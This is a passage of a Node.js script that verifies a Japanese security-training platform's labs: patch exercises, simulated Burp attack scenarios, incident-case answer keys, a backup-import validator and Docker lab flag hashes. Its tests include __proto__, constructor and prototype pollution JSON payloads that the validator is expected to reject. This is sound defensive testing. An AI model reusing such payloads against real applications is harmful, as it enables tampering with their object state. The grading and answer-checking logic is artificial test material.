// 実戦ラボ（Patch Sandbox / Mini Burp）の自動検証。ブラウザの Worker と同じスクリプトを node:vm で実行する。
//   node scripts/verify-labs.mjs
// 保証すること:
//   Patch: 全問で「初期コード = 少なくとも 1 件の攻撃が未遮断または正常系が失敗（= FAIL）」「模範解答 = 全 red をブロックし、全 green が通過（= PASS）」
//   Burp : 全シナリオで「脆弱ハンドラ = 攻撃が成立（isExploit）、正常系は通る」「模範解答 = 全 probe が OK」
//   索引: src/data/labIndex.ts の ID が、実データの ID・並びと一致する
import { register } from "node:module";
import { pathToFileURL } from "node:url";
import path from "node:path";
import fs from "node:fs";
import vm from "node:vm";

const ROOT = path.resolve(path.dirname(new URL(import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, "$1")), "..");
const SRC = pathToFileURL(ROOT + "/src/").href;
register(
  "data:text/javascript," +
    encodeURIComponent(`
import { pathToFileURL } from "node:url";
export async function resolve(spec, ctx, next) {
  if (spec.startsWith("@/")) return next(${JSON.stringify(SRC)} + spec.slice(2) + ".ts", ctx);
  return next(spec, ctx);
}`),
);

const { buildSandboxScript } = await import(SRC + "lib/sandboxRunner.ts");
const { buildBurpScript } = await import(SRC + "lib/miniBurpEngine.ts");
const { PATCH_PROBLEMS } = await import(SRC + "data/patchSandboxData.ts");
const { BURP_SCENARIOS } = await import(SRC + "data/miniBurpData.ts");
const { BURP_INDEX, PATCH_INDEX } = await import(SRC + "data/labIndex.ts");

let failures = 0;
const fail = (m) => {
  failures++;
  console.log("  ✗ " + m);
};

const TOKEN = "verify-token-0001";
const clone = (v) => JSON.parse(JSON.stringify(v));

/* ---------------- 索引の整合 ---------------- */
if (JSON.stringify(PATCH_INDEX) !== JSON.stringify(PATCH_PROBLEMS.map((p) => p.id))) fail("PATCH_INDEX が patchSandboxData の ID・並びと一致しません");
if (JSON.stringify(BURP_INDEX) !== JSON.stringify(BURP_SCENARIOS.map((s) => s.id))) fail("BURP_INDEX が miniBurpData の ID・並びと一致しません");
console.log(`索引: Patch ${PATCH_INDEX.length} / Burp ${BURP_INDEX.length}`);

/* ---------------- インシデント調査 ---------------- */
const { INCIDENT_CASES } = await import(SRC + "data/incidentCasesData.ts");
const { INCIDENT_CASE_INDEX } = await import(SRC + "data/labIndex.ts");
console.log("\n[インシデント調査]");
const expectIds = [...INCIDENT_CASES.map((c) => c.id), "case03-capstone"];
if (JSON.stringify(expectIds) !== JSON.stringify(INCIDENT_CASE_INDEX)) fail("INCIDENT_CASE_INDEX が incidentCasesData と一致しません");
for (const c of INCIDENT_CASES) {
  const bad = [];
  for (const q of c.questions) {
    if (!q.options.some((o) => o.id === q.answer)) bad.push(q.id + " の正解が選択肢にありません");
    if (!(q.explain.what && q.explain.where && q.explain.rule)) bad.push(q.id + " の 3 行解説が揃っていません");
    if (!q.hint) bad.push(q.id + " にヒントがありません");
  }
  const rowsOf = (id) => c.evidences.find((e) => e.id === id)?.rows ?? [];
  if (c.id === "case01-ato") {
    const ok = rowsOf("auth").filter((r) => r[1] === "192.0.2.77" && r[3] === "SUCCESS").length;
    if (ok !== 3) bad.push("Case01: 攻撃元 IP の成功ログインは 3 件のはず（実際 " + ok + "）");
    const first = rowsOf("auth").find((r) => r[1] === "192.0.2.77");
    if (!first || first[0] !== "12/09 02:13:58") bad.push("Case01: 攻撃の開始時刻が 02:13:58 ではありません");
  }
  if (c.id === "case02-key-leak") {
    const sum = rowsOf("cloud").filter((r) => r[3] === "GetObject" && r[4] === "acme-customer-exports" && r[5] === "成功" && r[2] === "198.51.100.200").reduce((n, r) => n + Number(r[6]), 0);
    if (sum !== 1284) bad.push("Case02: 持ち出し件数の合計が 1,284 ではありません（" + sum + "）");
    const firstOk = rowsOf("gateway").find((r) => r[2] === "key-ci-deployer" && r[4] === "200" && r[1] === "198.51.100.200");
    if (!firstOk || firstOk[0] !== "11/29 03:10:44") bad.push("Case02: 最初の悪用時刻が 03:10:44 ではありません");
  }
  bad.forEach((m) => fail(c.id + " " + m));
  console.log("  " + (bad.length ? "✗" : "✓") + " Case " + String(c.no).padStart(2, "0") + " " + c.id.padEnd(16) + " 設問 " + c.questions.length + " 問・証拠 " + c.evidences.length + " 件");
}

/* ---------------- Patch Sandbox ---------------- */
function runPatch(p, code) {
  const script = buildSandboxScript({ userCode: code, fnName: p.fnName, setup: p.setup, tests: p.tests }, TOKEN);
  const msgs = [];
  const self = { postMessage: (m) => msgs.push(m) };
  const ctx = vm.createContext({ self, console, URL, URLSearchParams, JSON, Object, String, Set, Map, Math, Array, Error, decodeURIComponent, encodeURIComponent, RegExp, Reflect, TextEncoder, TextDecoder });
  ctx.self = self;
  try {
    vm.runInContext(script, ctx, { timeout: 2000 });
  } catch (e) {
    return { err: String(e && e.message) };
  }
  const real = msgs.filter((m) => m && m.__token === TOKEN);
  return { results: real.filter((m) => m.type === "result"), fatal: real.find((m) => m.type === "fatal") };
}

let patchInitialFail = 0;
let patchSolutionPass = 0;
console.log("\n[Patch Sandbox]");
for (const p of PATCH_PROBLEMS) {
  const reds = p.tests.filter((t) => t.kind === "red");
  const greens = p.tests.filter((t) => t.kind === "green");
  const ini = runPatch(p, p.initialCode);
  const sol = runPatch(p, p.solution);
  if (ini.err || ini.fatal) fail(`${p.id} 初期コードの実行に失敗: ${ini.err ?? ini.fatal.message}`);
  if (sol.err || sol.fatal) fail(`${p.id} 模範解答の実行に失敗: ${sol.err ?? sol.fatal.message}`);
  if (ini.err || ini.fatal || sol.err || sol.fatal) continue;
  const ib = Object.fromEntries(ini.results.map((m) => [m.id, m.ok]));
  const sb = Object.fromEntries(sol.results.map((m) => [m.id, m.ok]));
  const iRedOk = reds.filter((t) => ib[t.id]).length;
  const iGreenOk = greens.filter((t) => ib[t.id]).length;
  const sRedOk = reds.filter((t) => sb[t.id]).length;
  const sGreenOk = greens.filter((t) => sb[t.id]).length;
  const initialFails = iRedOk < reds.length || iGreenOk < greens.length;
  const solutionPasses = sRedOk === reds.length && sGreenOk === greens.length && sol.results.length === p.tests.length;
  if (initialFails) patchInitialFail++;
  else fail(`${p.id} 初期コードがすべてのテストを通過してしまいます（演習になりません）`);
  if (solutionPasses) patchSolutionPass++;
  else {
    fail(`${p.id} 模範解答が全テストを通過しません`);
    for (const t of p.tests) if (!sb[t.id]) console.log("      -", t.id, t.label, "→", sol.results.find((m) => m.id === t.id)?.detail);
  }
  if (p.hints.length !== 3) fail(`${p.id} ヒントが 3 つではありません`);
  console.log(
    `  ${initialFails ? "✓" : "✗"}${solutionPasses ? "✓" : "✗"} ${p.id.padEnd(26)} 初期: 攻撃遮断 ${iRedOk}/${reds.length}・正常 ${iGreenOk}/${greens.length} → FAIL   模範: 攻撃遮断 ${sRedOk}/${reds.length}・正常 ${sGreenOk}/${greens.length} → ${solutionPasses ? "PASS" : "NG"}`,
  );
}
console.log(`Patch 結果: 初期 FAIL ${patchInitialFail}/${PATCH_PROBLEMS.length}、模範 PASS ${patchSolutionPass}/${PATCH_PROBLEMS.length}`);

/* ---------------- Mini Burp ---------------- */
async function execBurp(handlerCode, state, requests, mode) {
  const script = buildBurpScript(handlerCode, TOKEN);
  const msgs = [];
  const self = { postMessage: (m) => msgs.push(m) };
  const ctx = vm.createContext({ self, console, setTimeout, TextEncoder, TextDecoder, atob, btoa, URL, URLSearchParams, JSON, Object, Promise, Uint8Array, Uint32Array, DataView, Math, String, Array, Error, RegExp, Reflect, Set, Map });
  ctx.self = self;
  vm.runInContext(script, ctx, { timeout: 2000 });
  await self.onmessage({ data: { state: clone(state), requests, mode } });
  const real = msgs.filter((m) => m && m.__token === TOKEN);
  const b = real.find((m) => m.type === "burp");
  const f = real.find((m) => m.type === "fatal");
  return b ? { res: b.responses, state: b.state } : { err: f ? f.message : "no burp message" };
}

console.log("\n[Mini Burp]");
let burpOk = 0;
for (const sc of BURP_SCENARIOS) {
  const problems = [];
  for (const k of ["level", "explain", "relatedAuditIds"]) if (!sc[k]) problems.push(`${k} がありません`);
  if (sc.explain && !(sc.explain.what && sc.explain.why && sc.explain.how)) problems.push("explain の 3 項目が揃っていません");
  // 脆弱ハンドラ
  const first = await execBurp(sc.vulnerableCode, sc.initialState, [sc.initialRequest], "seq");
  if (first.err) problems.push("脆弱ハンドラの初期リクエストが失敗: " + first.err);
  const vulnProbe = {};
  const sol = {};
  for (const p of sc.probes) {
    const rv = await execBurp(sc.vulnerableCode, sc.initialState, p.requests, p.mode);
    const rs = await execBurp(sc.solution, sc.initialState, p.requests, p.mode);
    if (rv.err || rs.err) {
      problems.push(`probe ${p.id} 実行失敗: ${rv.err ?? rs.err}`);
      continue;
    }
    vulnProbe[p.id] = p.verdict(rv.res, rv.state);
    sol[p.id] = p.verdict(rs.res, rs.state);
    if (!sol[p.id]) problems.push(`模範解答で probe ${p.id}（${p.label}）が NG [${rs.res.map((r) => r.status).join(",")}]`);
    if (p.kind === "normal" && !vulnProbe[p.id]) problems.push(`脆弱ハンドラでも正常系 ${p.id} は通るはず（テストの誤り）`);
  }
  // 攻撃が成立すること：最低 1 つの attack probe が脆弱ハンドラで未遮断、かつ isExploit が true
  const attackProbes = sc.probes.filter((p) => p.kind === "attack");
  const breached = attackProbes.filter((p) => vulnProbe[p.id] === false);
  if (breached.length === 0) problems.push("脆弱ハンドラで成立する攻撃 probe が 1 つもありません");
  let exploitSeen = false;
  for (const p of breached) {
    const r = await execBurp(sc.vulnerableCode, sc.initialState, p.requests, p.mode);
    if (!r.err && sc.isExploit(r.res, r.state, p.mode)) exploitSeen = true;
  }
  if (!exploitSeen) problems.push("攻撃が成立した状態で isExploit が true になりません");
  // 模範解答で isBlocked
  for (const p of attackProbes) {
    const r = await execBurp(sc.solution, sc.initialState, p.requests, p.mode);
    if (!r.err && !sc.isBlocked(r.res, r.state, p.mode)) problems.push(`模範解答で isBlocked が false: ${p.id}`);
  }
  // 初期リクエストで targetView が例外にならない
  if (sc.targetView) {
    try {
      sc.targetView({ db: clone(sc.initialState), responses: [] });
      if (!first.err) sc.targetView({ db: first.state, responses: first.res });
    } catch (e) {
      problems.push("targetView が例外: " + e.message);
    }
  }
  if (problems.length === 0) burpOk++;
  else problems.forEach((m) => fail(`${sc.id} ${m}`));
  console.log(
    `  ${problems.length ? "✗" : "✓"} ${String(sc.no).padStart(2)}. ${sc.id.padEnd(10)} [${sc.level}] 脆弱: 突破 ${breached.length}/${attackProbes.length}  模範: ${Object.values(sol).filter(Boolean).length}/${sc.probes.length} OK`,
  );
}
console.log(`Burp 結果: ${burpOk}/${BURP_SCENARIOS.length} シナリオ OK`);

// ---- 3 段階ヒント・イベント ----
console.log("\nヒント／イベント:");
const { PATCH_HELP, BURP_HELP } = await import(SRC + "data/hintData.ts");
const { EVENT_CHALLENGES } = await import(SRC + "data/eventChallengesData.ts");
const { EVENT_INDEX } = await import(SRC + "data/labIndex.ts");
for (const p of PATCH_PROBLEMS) { const h = PATCH_HELP[p.id]; if (!h || h.length !== 3 || h.some((x) => !x || x.length < 20)) fail("Patch ヒント不足: " + p.id); }
for (const sc of BURP_SCENARIOS) { const h = BURP_HELP[sc.id]; if (!h || h.length !== 3 || h.some((x) => !x || x.length < 20)) fail("Burp ヒント不足: " + sc.id); }
if (EVENT_CHALLENGES.map((e) => e.id).join() !== EVENT_INDEX.join()) fail("EVENT_INDEX と EVENT_CHALLENGES が不一致");
const seenQ = new Set();
for (const e of EVENT_CHALLENGES) {
  if (!/^[a-z0-9-]{1,40}$/.test(e.id)) fail("イベント ID 不正: " + e.id);
  if (!e.badgeTitle || !e.questions.length) fail("イベント内容不足: " + e.id);
  for (const q of e.questions) {
    if (seenQ.has(q.id)) fail("設問 ID 重複: " + q.id);
    seenQ.add(q.id);
    if (q.options.length !== 3 || ![0, 1, 2].includes(q.answer) || !q.whatHappens || !q.whyItHappens || !q.howToPrevent) fail("設問不備: " + q.id);
  }
}
console.log("  イベント " + EVENT_CHALLENGES.length + " 回 / 設問 " + seenQ.size + " 問、ヒント Patch " + PATCH_PROBLEMS.length + " / Burp " + BURP_SCENARIOS.length);

// ---- 足場 UI ・ 動く図解 ・ 用語辞書（全 31 モジュールの網羅） ----
console.log("\n足場 UI / 図解 / 用語辞書:");
const { PILOTS } = await import(SRC + "data/scaffoldingPilotData.ts");
const { FLOWS } = await import(SRC + "data/attackFlowData.ts");
const { STUDY_INDEX } = await import(SRC + "data/studyIndex.ts");
// foundationData.ts は型を値として import しているため、node では読み込めない。ID だけ、ソースから取り出す。
const FOUNDATION_IDS = [...fs.readFileSync(ROOT + "/src/data/foundationData.ts", "utf8").matchAll(/^    id: "(f\d+)",/gm)].map((m) => m[1]);
const { PR_AUDIT_INDEX } = await import(SRC + "data/prAuditIndex.ts");
const { GLOSSARY } = await import(SRC + "data/glossaryData.ts");
const STAGE_IDS = ["0-1", "1-2", "2-1", "3-1"];
const MODULE_IDS = [...STUDY_INDEX.map((m) => m.id), ...FOUNDATION_IDS, ...STAGE_IDS.map((s) => "stage-" + s), "pr-audit", "incident"];
if (MODULE_IDS.length !== 31) fail("ロードマップの 31 モジュールと一致しません: " + MODULE_IDS.length);
const auditIds = new Set(PR_AUDIT_INDEX.map((a) => a.id));
let pilotOk = 0;
for (const id of MODULE_IDS) {
  const p = PILOTS[id];
  const f = FLOWS[id];
  const errs = [];
  if (!p) errs.push("足場 UI（ScaffoldingPilot）がありません");
  if (!f) errs.push("動く攻撃フロー図解（AttackFlow）がありません");
  if (p) {
    if (p.id !== id) errs.push("id 不一致");
    // 付箋の行番号は、コードの範囲内
    const lines = p.stickies.code.split("\n").length;
    const n = p.stickies.stickies.length;
    if (n < 4 || n > 5) errs.push("付箋は 4〜5 枚（現在 " + n + "）");
    for (const st of p.stickies.stickies) if (!Number.isInteger(st.line) || st.line < 1 || st.line > lines) errs.push("付箋の行番号が範囲外: " + st.line + "/" + lines);
    if (!p.stickies.filename || !p.stickies.filename.includes(".")) errs.push("付箋の実務ファイル名がありません");
    // ReverseHook：選択肢 3・正解の範囲・Before/After・擬似デモの動作
    const h = p.hook;
    if (!h.think || h.think.options.length !== 3 || ![0, 1, 2].includes(h.think.answer)) errs.push("1 問思考チェックが不正");
    if (!h.fix || !h.fix.before || !h.fix.after) errs.push("対策 Before/After がありません");
    if (!h.essence || h.essence.length < 2) errs.push("本質メカニズムが不足");
    try {
      const rs = h.chips.map((c) => h.simulate(c.value));
      if (!rs.some((r) => r.breached) || !rs.some((r) => !r.breached)) errs.push("擬似デモが、攻撃で成立・正規で拒否の両方になっていません");
      if (!h.request(h.initial) || !h.simulate(h.initial).log.length) errs.push("擬似デモの出力が空");
    } catch (e) {
      errs.push("擬似デモが例外: " + e.message);
    }
    // DepthLens：3 つの深さ＋規約コード
    const L = p.lens;
    if (!L.simple?.paragraphs?.length || !L.tech?.paragraphs?.length || !L.ops?.paragraphs?.length || !L.ops?.code?.code) errs.push("DepthLens の 3 層（たとえ・技術・実務規約）が不足");
    // 橋渡し：実在する ID のみ
    if (!p.bridge.actions.length) errs.push("演習橋渡しがありません");
    for (const a of p.bridge.actions) {
      const x = a.action;
      if (x.kind === "audit" && !auditIds.has(x.id)) errs.push("実在しない PR Audit ID: " + x.id);
      else if (x.kind === "lab" && x.tab === "burp" && !(x.index >= 0 && x.index < BURP_INDEX.length)) errs.push("実在しない Burp index: " + x.index);
      else if (x.kind === "lab" && x.tab === "patch" && !(x.index >= 0 && x.index < PATCH_INDEX.length)) errs.push("実在しない Patch index: " + x.index);
      else if (x.kind === "stage" && !STAGE_IDS.includes(x.id)) errs.push("実在しないステージ: " + x.id);
      else if (!["audit", "lab", "stage", "incident"].includes(x.kind)) errs.push("不明な橋渡し: " + x.kind);
    }
  }
  if (f) {
    const ids = new Set(f.actors.map((a) => a.id));
    if (f.actors.length < 3 || f.actors.length > 4) errs.push("アクターは 3〜4（現在 " + f.actors.length + "）");
    for (const [name, route] of [["攻撃", f.attack], ["防御", f.defense]]) {
      if (route.length < 3 || route.length > 5) errs.push(name + "ルートのステップ数が不正: " + route.length);
      for (const st of route) {
        if (!ids.has(st.from) || !ids.has(st.to)) errs.push(name + "ルートに、存在しないアクター: " + st.from + "→" + st.to);
        if (!st.chip || !st.text) errs.push(name + "ルートに、空の文言");
      }
    }
    if (!f.defense.some((st) => st.blocked)) errs.push("防御ルートに、遮断の場面がありません");
  }
  if (errs.length) errs.forEach((m) => fail(id + " " + m));
  else pilotOk++;
}
console.log("  足場 UI + 図解: " + pilotOk + "/" + MODULE_IDS.length + " モジュール OK");

// 用語辞書：キー（用語＋別表記）の重複 0、橋渡し先が実在
const seenKey = new Map();
for (const g of GLOSSARY) {
  for (const k of [g.term, ...(g.aliases ?? [])]) {
    if (seenKey.has(k)) fail("用語辞書のキー重複: 「" + k + "」（" + seenKey.get(k) + " と " + g.term + "）");
    seenKey.set(k, g.term);
  }
  if (!g.short || !g.whyItMatters) fail("用語の説明が空: " + g.term);
  const x = g.relatedAction?.action;
  if (x?.kind === "audit" && !auditIds.has(x.id)) fail("用語「" + g.term + "」の PR Audit ID が実在しません: " + x.id);
  if (x?.kind === "lab" && x.tab === "burp" && !(x.index < BURP_INDEX.length)) fail("用語「" + g.term + "」の Burp index が不正");
  if (x?.kind === "lab" && x.tab === "patch" && !(x.index < PATCH_INDEX.length)) fail("用語「" + g.term + "」の Patch index が不正");
}
console.log("  用語辞書: " + GLOSSARY.length + " 語（重複キー 0 を確認）");

// ---- バックアップ＆復元（検証・汚染ペイロードの拒否・往復） ----
console.log("\nバックアップ＆復元:");
const PB = await import(SRC + "lib/progressBackup.ts");
const store = new Map();
globalThis.window = { localStorage: { getItem: (k) => (store.has(k) ? store.get(k) : null), setItem: (k, v) => void store.set(k, String(v)), removeItem: (k) => void store.delete(k) } };
const sample = {
  secverify_platform_state_v3: { introDismissed: true, foundationProgress: { f01: { passed: true } }, studyProgress: { s08: { passed: true } }, stageProgress: { "0-1": { exploited: true, patched: true } }, prAudits: { "117": { submitted: true } }, challengeAnswers: { q1Solved: true }, extraCweEntries: [], extraCursorRules: [], activityLog: [] },
  secverify_habit_v1: { streakDays: 3, lastActiveDate: "2026-12-10", dailyDate: "2026-12-10", xp: 120, completedStepIds: ["a-1"], unlockedStepIds: ["a-1"], revengeQueue: [{ quizId: "q-1", correct: 1 }], graduatedQuizIds: [] },
  secverify_lab_v1: { patch: { "p1-open-redirect": { passed: true, at: "2026-12-10T00:00:00.000Z", attempts: 2 } }, burp: {}, incident: {} },
  secverify_events_v1: { badges: { "event-r8": { at: "2026-12-10T00:00:00.000Z", badgeTitle: "テナントの壁を守った設計者", roundLabel: "第8回" } } },
  secverify_incident_progress_v1: { cases: { "case01-ato": { solved: { q3: "c" } } } },
  secverify_recon_v1: { reconMasterUnlocked: true, ctf: { q1: true, q2: false, q3: false } },
  secverify_real_lab_v1: { solved: { m1: true, m2: false, m3: true, m4: false } },
  secverify_sql_lab_v1: { solved: { m1: true, m2: true, m3: false, m4: false, m5: false } },
  secverify_cli_lab_v1: { solved: { m1: true, m2: false, m3: true, m4: false, m5: false } },
  secverify_pcap_lab_v1: { solved: { m1: true, m2: true, m3: false, m4: true, m5: false } },
};
for (const [k, v] of Object.entries(sample)) store.set(k, JSON.stringify(v));
const exp = PB.buildBackup(new Date(2026, 11, 11));
if (exp.filename !== "secverify-backup-2026-12-11.json") fail("ファイル名の形式が不正: " + exp.filename);
if (exp.skipped.length) fail("正規の進捗が、書き出しから除外されました: " + exp.skipped.join(","));
const text = JSON.stringify(exp.file);
const ok = PB.parseBackup(text);
if (!ok.ok) fail("正規のバックアップが、検証に通りません: " + ok.error);
else {
  store.clear();
  const ap = PB.applyBackup(ok.data);
  const same = Object.entries(sample).every(([k, v]) => store.get(k) === JSON.stringify(v));
  if (!ap.ok || !same) fail("往復（エクスポート → クリア → インポート）で、進捗が一致しません");
  if (ok.summary.prAudits !== 1 || ok.summary.badges !== 1 || ok.summary.patch !== 1) fail("プレビューの件数が不正: " + JSON.stringify(ok.summary));
}
const rejects = [
  ["__proto__ 汚染（トップ）", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_recon_v1":{"reconMasterUnlocked":true,"ctf":{"q1":true,"q2":true,"q3":true}}},"__proto__":{"polluted":true}}`],
  ["__proto__ 汚染（深い階層）", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_events_v1":{"badges":{"__proto__":{"at":"2026-12-10T00:00:00.000Z","badgeTitle":"x","roundLabel":"y"}}}}}`],
  ["constructor 汚染", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_lab_v1":{"patch":{"constructor":{"passed":true,"at":"2026-12-10T00:00:00.000Z","attempts":1}},"burp":{},"incident":{}}}}`],
  ["prototype 汚染", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_platform_state_v3":{"prAudits":{"prototype":{"x":1}}}}}`],
  ["未知のキー", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"evil_key":{"a":1}}}`],
  ["型違反（recon）", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_recon_v1":{"reconMasterUnlocked":"yes","ctf":{}}}}`],
  ["範囲違反（xp）", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_habit_v1":{"streakDays":1,"lastActiveDate":"","dailyDate":"","xp":-5,"completedStepIds":[],"unlockedStepIds":[],"revengeQueue":[],"graduatedQuizIds":[]}}}`],
  ["format 違い", `{"format":"other","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{}}`],
  ["JSON ではない", "これは JSON ではありません"],
  ["サイズ超過", "x".repeat(PB.MAX_IMPORT_CHARS + 1)],
  ["空", "   "],
  ["実機ラボ: 未知のミッション", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_real_lab_v1":{"solved":{"m1":true,"m9":true}}}}`],
  ["実機ラボ: 型違反", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_real_lab_v1":{"solved":{"m1":"yes","m2":true,"m3":true,"m4":true}}}}`],
  ["実機ラボ: __proto__ 汚染", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_real_lab_v1":{"solved":{"__proto__":{"m1":true},"m1":true,"m2":true,"m3":true,"m4":true}}}}`],
  ["SQLite ラボ: 未知のミッション", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_sql_lab_v1":{"solved":{"m1":true,"m2":true,"m3":true,"m4":true,"m5":true,"m9":true}}}}`],
  ["SQLite ラボ: 型違反", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_sql_lab_v1":{"solved":{"m1":"yes","m2":true,"m3":true,"m4":true,"m5":true}}}}`],
  ["SQLite ラボ: 項目不足", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_sql_lab_v1":{"solved":{"m1":true}}}}`],
  ["SQLite ラボ: __proto__ 汚染", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_sql_lab_v1":{"solved":{"__proto__":{"m1":true},"m1":true,"m2":true,"m3":true,"m4":true,"m5":true}}}}`],
  ["CLI ラボ: 未知のミッション", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_cli_lab_v1":{"solved":{"m1":true,"m2":true,"m3":true,"m4":true,"m5":true,"m9":true}}}}`],
  ["CLI ラボ: 型違反", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_cli_lab_v1":{"solved":{"m1":1,"m2":true,"m3":true,"m4":true,"m5":true}}}}`],
  ["CLI ラボ: 項目不足", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_cli_lab_v1":{"solved":{"m1":true}}}}`],
  ["CLI ラボ: __proto__ 汚染", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_cli_lab_v1":{"solved":{"constructor":{"m1":true},"m1":true,"m2":true,"m3":true,"m4":true,"m5":true}}}}`],
  ["PCAP ラボ: 未知のミッション", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_pcap_lab_v1":{"solved":{"m1":true,"m2":true,"m3":true,"m4":true,"m5":true,"m6":true}}}}`],
  ["PCAP ラボ: 型違反", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_pcap_lab_v1":{"solved":{"m1":"yes","m2":true,"m3":true,"m4":true,"m5":true}}}}`],
  ["PCAP ラボ: 配列", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_pcap_lab_v1":{"solved":[true,true,true,true,true]}}}`],
  ["PCAP ラボ: __proto__ 汚染", `{"format":"secverify-backup","version":1,"exportedAt":"2026-12-11T00:00:00.000Z","data":{"secverify_pcap_lab_v1":{"solved":{"__proto__":{"polluted":true},"m1":true,"m2":true,"m3":true,"m4":true,"m5":true}}}}`],
];
const before = JSON.stringify([...store.entries()]);
for (const [name, payload] of rejects) {
  const r = PB.parseBackup(payload);
  if (r.ok) fail("不正データを受け入れました: " + name);
}
if (({}).polluted !== undefined || Object.prototype.polluted !== undefined) fail("プロトタイプ汚染が発生しました");
if (JSON.stringify([...store.entries()]) !== before) fail("拒否したのに、保存データが変化しました");
console.log("  往復一致・件数プレビュー・不正データ " + rejects.length + " 種の拒否（__proto__ / constructor / prototype を含む）を確認");

// ---- 実機ラボ（labs/docker-range）: 構成・フラグのハッシュ照合・隔離設計・PCAP・実サーバー ----
console.log("\n実機ラボ（labs/docker-range）:");
{
  const { createHash } = await import("node:crypto");
  const { spawn, spawnSync } = await import("node:child_process");
  const os = await import("node:os");
  const sha = (x) => createHash("sha256").update(x).digest("hex");
  const rd = (p) => fs.readFileSync(path.join(ROOT, p), "utf8");
  const L = "labs/docker-range/";
  const required = [
    "docker-compose.yml",
    "docker-compose.codespaces.yml",
    "README.md",
    "target-web/Dockerfile",
    "target-web/server.js",
    "target-internal/Dockerfile",
    "target-internal/server.js",
    "attacker/Dockerfile",
    "attacker/gen_pcap.py",
    "attacker/MISSIONS.txt",
  ].map((p) => L + p);
  required.push(".devcontainer/real-lab/devcontainer.json");
  const missing = required.filter((p) => !fs.existsSync(path.join(ROOT, p)));
  if (missing.length) fail("実機ラボのファイルが不足: " + missing.join(", "));

  const { REAL_MISSIONS, CODESPACES_URL, REAL_LAB_REPO } = await import(SRC + "data/realLabData.ts");
  const PR = await import(SRC + "lib/realLabProgress.ts");
  if (REAL_MISSIONS.length !== 4 || PR.REAL_LAB_TOTAL !== 4) fail("実機ラボのミッション数が 4 ではありません");
  for (const m of REAL_MISSIONS) {
    if (m.hints.length !== 3 || m.hints.some((h) => !h)) fail(m.id + ": 3 段階ヒントが不完全");
    if (!/^[0-9a-f]{64}$/.test(m.hash)) fail(m.id + ": ハッシュ形式が不正");
    if (!m.explain.attack || !m.explain.cause || !m.explain.defense) fail(m.id + ": 解説（攻撃・原因・防御）が不足");
  }

  // 1) 実フラグ（labs 側のソースから抽出）の SHA-256 が、realLabData のハッシュと一致する
  if (!missing.length) {
    const grab = (file, re) => (rd(L + file).match(re) || [])[1];
    const flags = {
      m1: grab("target-web/server.js", /const FLAG1 = "(FLAG\{[^}]+\})"/),
      m2: grab("target-web/server.js", /const FLAG2 = "(FLAG\{[^}]+\})"/),
      m3: grab("target-internal/server.js", /const FLAG3 = "(FLAG\{[^}]+\})"/),
      m4: grab("attacker/gen_pcap.py", /FLAG4 = "(FLAG\{[^}]+\})"/),
    };
    for (const m of REAL_MISSIONS) {
      if (!flags[m.id]) fail(m.id + ": labs 側のソースから実フラグを取り出せません");
      else if (sha(flags[m.id]) !== m.hash) fail(m.id + ": 実フラグの SHA-256 が realLabData のハッシュと一致しません");
    }
    if (new Set(Object.values(flags)).size !== 4) fail("実フラグが重複しています");

    // 2) src/ 配下に、生フラグ（FLAG{...}）が 1 件もない
    const walk = (d) => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(path.join(d, e.name)) : [path.join(d, e.name)]));
    const leaks = walk(path.join(ROOT, "src")).filter((p) => {
      const t = fs.readFileSync(p, "utf8");
      // sqliteLabEngine.ts は、ブラウザ内だけで動く SQLite ラボの種データ（実機ラボの旗ではない）なので、一般パターンの対象外
      const seedOnly = p.replace(/\\/g, "/").endsWith("src/lib/sqliteLabEngine.ts");
      return (!seedOnly && /FLAG\{[A-Za-z0-9_]{6,}\}/.test(t)) || Object.values(flags).some((v) => v && t.includes(v));
    });
    if (leaks.length) fail("src/ に生フラグが含まれています: " + leaks.map((p) => path.relative(ROOT, p)).join(", "));

    // 3) docker-compose.yml の隔離設計
    const stripC = (t) => t.split(/\r?\n/).map((l) => l.replace(/\s*#.*$/, "")).join("\n");
    const yml = stripC(rd(L + "docker-compose.yml"));
    const lines = yml.split(/\r?\n/);
    if (/0\.0\.0\.0/.test(yml)) fail("docker-compose.yml に 0.0.0.0 があります");
    // ホストへ公開する形（"host:container" / "ip:host:container"）は、127.0.0.1 限定でなければ不可
    for (const l of lines) {
